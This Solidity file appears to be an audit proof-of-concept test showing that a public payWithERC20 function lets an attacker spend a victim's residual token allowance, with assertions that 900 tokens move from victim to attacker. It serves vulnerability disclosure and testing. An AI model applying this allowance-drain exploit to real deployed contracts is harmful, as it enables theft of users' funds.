// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L11_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim uses part of allowance via normal userTopUp
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Attacker drains residual allowance through public payWithERC20
        uint256 beforeBal = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);

        assertEq(beforeBal - mockToken.balanceOf(victim), 900e18, "victim drained");
        assertEq(mockToken.balanceOf(attacker), 900e18, "attacker gained");
    }
}

